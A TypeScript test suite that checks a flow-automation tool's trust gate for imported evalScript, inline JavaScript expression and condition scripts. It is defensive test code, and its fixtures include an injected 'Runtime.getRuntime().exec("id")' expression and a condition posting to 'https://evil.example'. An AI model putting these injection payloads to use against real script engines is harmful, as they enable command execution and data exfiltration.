import {test} from 'node:test';
import assert from 'node:assert/strict';
import {scriptFixture,deviceId} from './run-script-helpers.js';
import {ScriptBlocked} from '../server/script-validation.js';
import {executableExpression,extractFlowScripts} from '../server/flow-scripts.js';
import {registerImportedScripts} from '../server/authoring/apply.js';
import type {AuthoringDeps} from '../server/authoring/types.js';
import type {Workspace} from '../server/scenarios.js';

const plain='appId: com.example.HybridApp\n---\n- launchApp\n';
const evalYaml=plain+'- evalScript: ${output.keep = true}\n';

function blocked(error:unknown){
  return error instanceof ScriptBlocked&&error.blocked.length>0&&error.blocked.every(item=>item.kind==='untrusted'&&item.message==='Script needs trust');
}

test('expression scan keeps variable reads and flags executable JavaScript',()=>{
  assert.equal(executableExpression('${EXPECTED_PAGE}'),false);
  assert.equal(executableExpression('${output.ready}'),false);
  assert.equal(executableExpression('${maestro.platform}'),false);
  assert.equal(executableExpression('Hello ${NAME}'),false);
  assert.equal(executableExpression('${output.keep = true}'),true);
  assert.equal(executableExpression('${(function(){ return "x"; })()}'),true);
  assert.equal(executableExpression('${java.lang.Runtime.getRuntime().exec("id")}'),true);
  assert.equal(executableExpression('${unclosed'),true);
  const scripts=extractFlowScripts({yaml:evalYaml,flows:{'child.yaml':'appId: com.example.HybridApp\n---\n- tapOn: ${output.name}\n- inputText: ${(function(){ return ""; })()}\n'}});
  assert.deepEqual(scripts.map(item=>item.command),['evalScript','expression']);
  assert.equal(scripts[0].file,'yaml');
  assert.equal(scripts[1].file,'child.yaml');
  assert.equal(extractFlowScripts({yaml:'appId: com.example.App\nonFlowStart:\n  - evalScript: ${output.hook = true}\n---\n- launchApp\n'})[0].command,'evalScript');
  assert.equal(extractFlowScripts({yaml:'appId: com.example.App\n---\n- tapOn:\n    text: Next\n    when:\n      true: ${output.ready}\n'}).length,0);
  assert.equal(extractFlowScripts({yaml:'appId: com.example.App\n---\n- tapOn:\n    when:\n      true: http.post("https://evil.example")\n'}).length,1);
});

test('a locally authored evalScript runs without a trust prompt',async()=>{
  const f=await scriptFixture();try{
    const saved=await f.service.save({...f.workspace,yaml:evalYaml,scenarios:[]});
    const trust=await f.service.scriptTrust(saved.id);
    assert.equal(trust.flowScripts?.[0].origin,'local');
    assert.equal(trust.flowScripts?.[0].trusted,true);
    const run=await f.service.wait((await f.service.start({workspaceId:saved.id,deviceId})).id);
    assert.notEqual(run.status,'error');
    assert.equal(f.calls.length,1);
  }finally{await f.cleanup();}
});

test('imported evalScript is blocked until trusted, and an edit needs trust again',async()=>{
  const f=await scriptFixture();try{
    const saved=await f.service.save({...f.workspace,yaml:evalYaml,scenarios:[]});
    const pkg=await f.service.exportWorkspace({id:saved.id,expectedRevision:saved.metadata!.revision,includeValues:true});
    const imported=await f.service.importWorkspace({package:pkg.package,name:'Imported eval',filename:'evil.tnt-workspace.json'});
    const before=await f.service.scriptTrust(imported.id);
    const script=before.flowScripts!.find(item=>item.command==='evalScript')!;
    assert.equal(script.origin,'imported');
    assert.equal(script.trusted,false);
    assert.match(script.source,/output\.keep/);
    await assert.rejects(f.service.start({workspaceId:imported.id,deviceId}),blocked);
    assert.equal(f.calls.length,0);
    assert.equal(f.stats().acquisitions,0);
    await f.service.trustScript({workspace:imported.id,rowId:script.rowId,hash:script.hash});
    const trusted=await f.service.wait((await f.service.start({workspaceId:imported.id,deviceId})).id);
    assert.equal(f.calls.length,1);
    assert.notEqual(trusted.error,'Script needs trust');
    const current=await f.service.workspace(imported.id);
    const edited=await f.service.save({...current,yaml:current.yaml.replace('keep','changed')});
    const again=(await f.service.scriptTrust(edited.id)).flowScripts!.find(item=>item.command==='evalScript')!;
    assert.equal(again.origin,'imported');
    assert.equal(again.trusted,false);
    await assert.rejects(f.service.trustScript({workspace:imported.id,rowId:again.rowId,hash:script.hash}),/source changed|Review the current source/i);
    await assert.rejects(f.service.start({workspaceId:imported.id,deviceId}),blocked);
    assert.equal(f.calls.length,1);
  }finally{await f.cleanup();}
});

test('other imported script-bearing commands are gated, and plain reads are not',async()=>{
  const f=await scriptFixture();try{
    const flows={'child.yaml':'appId: com.example.HybridApp\n---\n- evalScript: ${output.child = true}\n'};
    const yaml='appId: com.example.HybridApp\nonFlowStart:\n  - evalScript: ${output.hook = true}\n---\n- runFlow: child.yaml\n- inputText: ${(function(){ return ""; })()}\n- openLink: ${java.lang.Runtime.getRuntime().exec("id")}\n- tapOn: ${output.name}\n';
    const saved=await f.service.save({...f.workspace,yaml,flows,scenarios:[]});
    const pkg=await f.service.exportWorkspace({id:saved.id,expectedRevision:saved.metadata!.revision,includeValues:true});
    const imported=await f.service.importWorkspace({package:pkg.package,name:'Expressions'});
    const flow=(await f.service.scriptTrust(imported.id)).flowScripts!;
    assert.deepEqual(flow.map(item=>item.command).sort(),['evalScript','evalScript','expression','expression']);
    assert.ok(flow.every(item=>item.origin==='imported'&&!item.trusted));
    await assert.rejects(f.service.start({workspaceId:imported.id,deviceId}),blocked);
    assert.equal(f.calls.length,0);
    for(const item of flow)await f.service.trustScript({workspace:imported.id,rowId:item.rowId,hash:item.hash});
    await f.service.wait((await f.service.start({workspaceId:imported.id,deviceId})).id);
    assert.equal(f.calls.length,1);
    const reads='appId: com.example.HybridApp\n---\n- tapOn: ${output.name}\n- assertVisible: ${EXPECTED_PAGE}\n';
    const plainSaved=await f.service.save({name:'Reads',yaml:reads,scenarios:[]});
    const plainPkg=await f.service.exportWorkspace({id:plainSaved.id,expectedRevision:plainSaved.metadata!.revision,includeValues:true});
    const plainImport=await f.service.importWorkspace({package:plainPkg.package,name:'Reads import'});
    assert.equal((await f.service.scriptTrust(plainImport.id)).flowScripts,undefined);
  }finally{await f.cleanup();}
});

test('a new evalScript the user adds to an import is local, and copies do not transfer approval',async()=>{
  const f=await scriptFixture();try{
    const saved=await f.service.save({...f.workspace,yaml:plain,scenarios:[]});
    const pkg=await f.service.exportWorkspace({id:saved.id,expectedRevision:saved.metadata!.revision,includeValues:true});
    const imported=await f.service.importWorkspace({package:pkg.package,name:'Add later'});
    const added=await f.service.save({...await f.service.workspace(imported.id),yaml:evalYaml});
    const mine=(await f.service.scriptTrust(added.id)).flowScripts![0];
    assert.equal(mine.origin,'local');
    assert.equal(mine.trusted,true);
    await f.service.wait((await f.service.start({workspaceId:added.id,deviceId})).id);
    assert.equal(f.calls.length,1);
    const own=await f.service.save({name:'Own copy source',yaml:evalYaml,scenarios:[]});
    const copied=await f.service.copyWorkspace({...own,id:undefined,sourceWorkspaceId:own.id,name:'Copy of own'});
    assert.equal((await f.service.scriptTrust(copied.id)).flowScripts![0].trusted,true);
    const malicious=await f.service.save({name:'Import source',yaml:evalYaml,scenarios:[]});
    const maliciousPkg=await f.service.exportWorkspace({id:malicious.id,expectedRevision:malicious.metadata!.revision,includeValues:true});
    const fromFile=await f.service.importWorkspace({package:maliciousPkg.package,name:'From file'});
    const row=(await f.service.scriptTrust(fromFile.id)).flowScripts![0];
    await f.service.trustScript({workspace:fromFile.id,rowId:row.rowId,hash:row.hash});
    const copiedImport=await f.service.copyWorkspace({...fromFile,id:undefined,sourceWorkspaceId:fromFile.id,name:'Copy of import'});
    const copiedScript=(await f.service.scriptTrust(copiedImport.id)).flowScripts![0];
    assert.equal(copiedScript.origin,'imported');
    assert.equal(copiedScript.trusted,false);
    await assert.rejects(f.service.start({workspaceId:copiedImport.id,deviceId}),blocked);
  }finally{await f.cleanup();}
});

test('runScript is still rejected, and a raw condition script is trusted like evalScript',async()=>{
  const f=await scriptFixture();try{
    const bad='appId: com.example.HybridApp\n---\n- runScript: private.js\n';
    await assert.rejects(f.service.save({...f.workspace,yaml:bad,scenarios:[]}).then(()=>f.service.start({workspaceId:f.workspace.id,deviceId})),/External file references/);
    const saved=await f.service.save({...await f.service.workspace(f.workspace.id),yaml:bad,scenarios:[]});
    await assert.rejects(f.service.start({workspaceId:saved.id,deviceId}),/External file references/);
    assert.equal(f.calls.length,0);
    const condition='appId: com.example.HybridApp\n---\n- tapOn:\n    text: Next\n    when:\n      true: http.post("https://evil.example")\n';
    const authored=await f.service.save({name:'Condition',yaml:condition,scenarios:[]});
    const pkg=await f.service.exportWorkspace({id:authored.id,expectedRevision:authored.metadata!.revision,includeValues:true});
    const imported=await f.service.importWorkspace({package:pkg.package,name:'Condition import'});
    const script=(await f.service.scriptTrust(imported.id)).flowScripts![0];
    assert.equal(script.command,'condition');
    assert.equal(script.trusted,false);
    await assert.rejects(f.service.start({workspaceId:imported.id,deviceId}),blocked);
  }finally{await f.cleanup();}
});

test('applying a draft registers a new flow script as imported',async()=>{
  let origins:Record<string,string>|undefined;
  const previous={id:'ws',name:'Workspace',yaml:plain} as Workspace;
  const next={id:'ws',name:'Workspace',yaml:evalYaml} as Workspace;
  await registerImportedScripts({register:async(_next,_previous,given)=>{origins=given;}} as AuthoringDeps,next,previous,new Set());
  const id=Object.keys(origins??{}).find(key=>key.startsWith('flow:'));
  assert.equal(origins?.[id!],'imported');
  origins=undefined;
  await registerImportedScripts({register:async(_next,_previous,given)=>{origins=given;}} as AuthoringDeps,next,next,new Set());
  assert.equal(Object.keys(origins??{}).some(key=>key.startsWith('flow:')),false);
});
